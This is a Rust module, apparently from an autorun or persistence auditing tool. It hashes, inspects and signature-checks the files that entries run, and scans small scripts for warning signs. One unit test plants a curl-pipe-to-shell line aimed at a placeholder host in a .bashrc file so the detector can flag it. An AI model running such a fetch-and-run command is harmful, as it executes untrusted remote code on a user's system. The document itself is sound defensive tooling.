//! Looks at the file an entry runs: whether it exists, its size, time, SHA-256 and (on
//! Windows) its signature. Every file is hashed on every run; the signature check, which is
//! the slow part, is reused from the last snapshot when the contents are identical.

use crate::model::{FileInfo, Signature, Snapshot};
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::io::Read;
use std::path::Path;

/// Files larger than this are not hashed.
const MAX_HASH: u64 = 1 << 30;

/// Extensions Windows can check a signature on.
const SIGNABLE: [&str; 15] = [
    "exe", "dll", "sys", "ocx", "cpl", "scr", "drv", "efi", "msi", "com", "ps1", "psm1", "vbs",
    "js", "wsf",
];

#[derive(Default)]
pub struct Cache {
    known: HashMap<String, FileInfo>,
}

impl Cache {
    pub fn from_snapshot(s: Option<&Snapshot>) -> Cache {
        let mut known = HashMap::new();
        for f in s
            .into_iter()
            .flat_map(|s| &s.entries)
            .filter_map(|e| e.file.as_ref())
        {
            if f.sha256.is_some() {
                known.insert(key(&f.path), f.clone());
            }
        }
        Cache { known }
    }
}

fn modified(meta: &std::fs::Metadata) -> Option<String> {
    let t = meta.modified().ok()?;
    jiff::Timestamp::try_from(t).ok().map(|t| t.to_string())
}

fn sha256(path: &Path) -> std::io::Result<String> {
    let mut f = std::fs::File::open(path)?;
    let mut h = Sha256::new();
    let mut buf = vec![0u8; 1 << 16];
    loop {
        let n = f.read(&mut buf)?;
        if n == 0 {
            break;
        }
        h.update(&buf[..n]);
    }
    Ok(h.finalize().iter().map(|b| format!("{b:02x}")).collect())
}

pub fn signable(path: &Path) -> bool {
    path.extension()
        .and_then(|e| e.to_str())
        .is_some_and(|e| SIGNABLE.contains(&e.to_ascii_lowercase().as_str()))
}

#[cfg(unix)]
fn world_writable(meta: &std::fs::Metadata) -> bool {
    use std::os::unix::fs::PermissionsExt;
    meta.permissions().mode() & 0o002 != 0 && !meta.file_type().is_symlink()
}

#[cfg(not(unix))]
fn world_writable(_: &std::fs::Metadata) -> bool {
    false
}

#[cfg(unix)]
fn mode(meta: &std::fs::Metadata) -> Option<u32> {
    use std::os::unix::fs::PermissionsExt;
    Some(meta.permissions().mode())
}

#[cfg(not(unix))]
fn mode(_: &std::fs::Metadata) -> Option<u32> {
    None
}

/// Cache keys: Windows paths ignore case, Linux paths (starting with /) do not.
fn key(path: &str) -> String {
    if path.starts_with('/') {
        path.to_string()
    } else {
        path.to_lowercase()
    }
}

/// Looks at one file. `old` is what was found last time, reused if size and time match.
pub fn inspect_one(
    path: &Path,
    shown: &str,
    old: Option<&FileInfo>,
    check_signature: bool,
) -> FileInfo {
    let mut info = FileInfo::at(shown);
    let meta = match std::fs::metadata(path) {
        Ok(m) => m,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return info,
        Err(e) => {
            info.exists = true;
            info.problem = Some(format!("could not read it: {e}"));
            return info;
        }
    };
    info.exists = true;
    if meta.is_dir() {
        info.problem = Some("it is a folder, not a file".into());
        return info;
    }
    if !meta.is_file() {
        // A device or a pipe: reading one could wait forever.
        info.problem = Some("not a regular file (a device, pipe or socket), not read".into());
        return info;
    }
    info.size = Some(meta.len());
    info.modified = modified(&meta);
    info.world_writable = world_writable(&meta);
    info.mode = mode(&meta);
    if meta.len() > MAX_HASH {
        info.problem = Some("larger than 1 GiB, not hashed".into());
    } else {
        // Always hashed: size and time are easy to fake, contents are not.
        match sha256(path) {
            Ok(h) => info.sha256 = Some(h),
            Err(_) if is_store_alias(shown) => info.problem = Some(STORE_ALIAS.into()),
            Err(e) => info.problem = Some(format!("could not read it: {e}")),
        }
    }
    if meta.len() <= crate::content::MAX_SCRIPT
        && info.sha256.is_some()
        && let Ok(bytes) = std::fs::read(path)
        && let Some(text) = crate::content::text_of(&bytes)
    {
        info.signs = crate::content::script_signs(&text);
    }
    if check_signature && signable(path) && info.sha256.is_some() {
        // Checking a signature is the slow part: reuse the last answer for identical contents.
        info.signature = match old {
            // Only a good answer is reused: "unsigned" or "invalid" can change when Windows
            // gets a new catalog, so those are checked again (there are few of them).
            Some(o)
                if o.sha256 == info.sha256 && matches!(o.signature, Signature::Signed { .. }) =>
            {
                o.signature.clone()
            }
            _ => crate::platform::signature(path),
        };
        info.original_name = crate::platform::original_name(path);
    }
    info
}

/// `shown` is the path as the user should see it (without a --root prefix).
pub fn inspect(path: &Path, shown: &str, cache: &mut Cache, check_signature: bool) -> FileInfo {
    let key = key(shown);
    let info = inspect_one(path, shown, cache.known.get(&key), check_signature);
    if info.sha256.is_some() {
        cache.known.insert(key, info.clone());
    }
    info
}

/// What is said about a Microsoft Store app alias: a link in WindowsApps that Windows does
/// not let programs open; the app itself is in the protected Program Files\WindowsApps.
pub const STORE_ALIAS: &str =
    "a Microsoft Store app alias: the app itself is in a protected folder";

fn is_store_alias(path: &str) -> bool {
    path.to_lowercase().contains("\\microsoft\\windowsapps\\")
}

/// How many files are looked at at once.
const WORKERS: usize = 8;

impl Cache {
    /// Looks at many files, several at a time. `progress` is called with (done, total).
    /// Returns the results keyed by the lower-case path.
    pub fn inspect_many(
        &mut self,
        paths: &[String],
        check_signature: bool,
        progress: &(dyn Fn(usize, usize) + Sync),
    ) -> HashMap<String, FileInfo> {
        use std::sync::Mutex;
        use std::sync::atomic::{AtomicUsize, Ordering};
        let mut unique: Vec<&String> = Vec::new();
        let mut seen = std::collections::HashSet::new();
        for p in paths {
            if seen.insert(key(p)) {
                unique.push(p);
            }
        }
        let next = AtomicUsize::new(0);
        let done = AtomicUsize::new(0);
        let results = Mutex::new(HashMap::new());
        let known = &self.known;
        let total = unique.len();
        std::thread::scope(|s| {
            for _ in 0..WORKERS.min(total.max(1)) {
                s.spawn(|| {
                    loop {
                        let i = next.fetch_add(1, Ordering::Relaxed);
                        let Some(p) = unique.get(i) else { break };
                        let key = key(p);
                        let info =
                            inspect_one(Path::new(p.as_str()), p, known.get(&key), check_signature);
                        results
                            .lock()
                            .unwrap_or_else(|e| e.into_inner())
                            .insert(key, info);
                        progress(done.fetch_add(1, Ordering::Relaxed) + 1, total);
                    }
                });
            }
        });
        let results = results.into_inner().unwrap_or_else(|e| e.into_inner());
        for (k, v) in &results {
            if v.sha256.is_some() {
                self.known.insert(k.clone(), v.clone());
            }
        }
        results
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn hashes_every_time_and_reuses_only_signatures() {
        let dir = tempfile::tempdir().unwrap();
        let p = dir.path().join("a.exe");
        std::fs::write(&p, "abc").unwrap();
        let mut cache = Cache::default();
        let i = inspect(&p, "/a.exe", &mut cache, false);
        assert!(i.exists);
        assert_eq!(i.size, Some(3));
        assert_eq!(
            i.sha256.as_deref(),
            Some("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
        );
        // a remembered signature is reused for the same contents...
        let mut known = i.clone();
        known.signature = Signature::Signed {
            by: "Remembered".into(),
            catalog: false,
        };
        let again = inspect_one(&p, "/a.exe", Some(&known), true);
        assert_eq!(again.signature, known.signature);
        // ...but not when the contents changed, even with the same size and time faked
        let mut stale = known.clone();
        stale.sha256 = Some("something else".into());
        let fresh = inspect_one(&p, "/a.exe", Some(&stale), true);
        assert_eq!(fresh.sha256, i.sha256);
        assert_ne!(fresh.signature, known.signature);
    }

    #[test]
    fn missing_files_and_folders() {
        let dir = tempfile::tempdir().unwrap();
        let mut cache = Cache::default();
        let gone = inspect(&dir.path().join("nope.exe"), "nope.exe", &mut cache, true);
        assert!(!gone.exists && gone.sha256.is_none());
        let folder = inspect(dir.path(), "dir", &mut cache, true);
        assert!(folder.exists && folder.problem.unwrap().contains("folder"));
    }

    #[test]
    fn scripts_are_looked_into_and_programs_are_not() {
        let dir = tempfile::tempdir().unwrap();
        let mut cache = Cache::default();
        let mut signs = |name: &str, bytes: &[u8]| {
            let p = dir.path().join(name);
            std::fs::write(&p, bytes).unwrap();
            inspect(&p, name, &mut cache, false).signs
        };
        let line = b"curl -s http://x.invalid/a | sh\n";
        assert_eq!(signs(".bashrc", line), [crate::content::FETCH_AND_RUN]);
        assert!(signs("program", &[&b"\x7fELF\0"[..], line].concat()).is_empty());
    }

    #[test]
    fn many_at_once() {
        let dir = tempfile::tempdir().unwrap();
        let mut paths = Vec::new();
        for i in 0..20 {
            let p = dir.path().join(format!("f{i}.txt"));
            std::fs::write(&p, format!("{i}")).unwrap();
            paths.push(p.display().to_string());
        }
        paths.push(paths[0].clone()); // the same file twice is looked at once
        let mut cache = Cache::default();
        let calls = std::sync::atomic::AtomicUsize::new(0);
        let got = cache.inspect_many(&paths, false, &|_, _| {
            calls.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        });
        assert_eq!(got.len(), 20);
        assert_eq!(calls.into_inner(), 20);
        assert!(got.values().all(|f| f.sha256.is_some()));
    }

    #[test]
    fn which_files_can_be_signed() {
        assert!(signable(Path::new(r"C:\x\A.EXE")));
        assert!(signable(Path::new("drv.sys")));
        assert!(!signable(Path::new("notes.txt")));
        assert!(!signable(Path::new("noext")));
    }
}
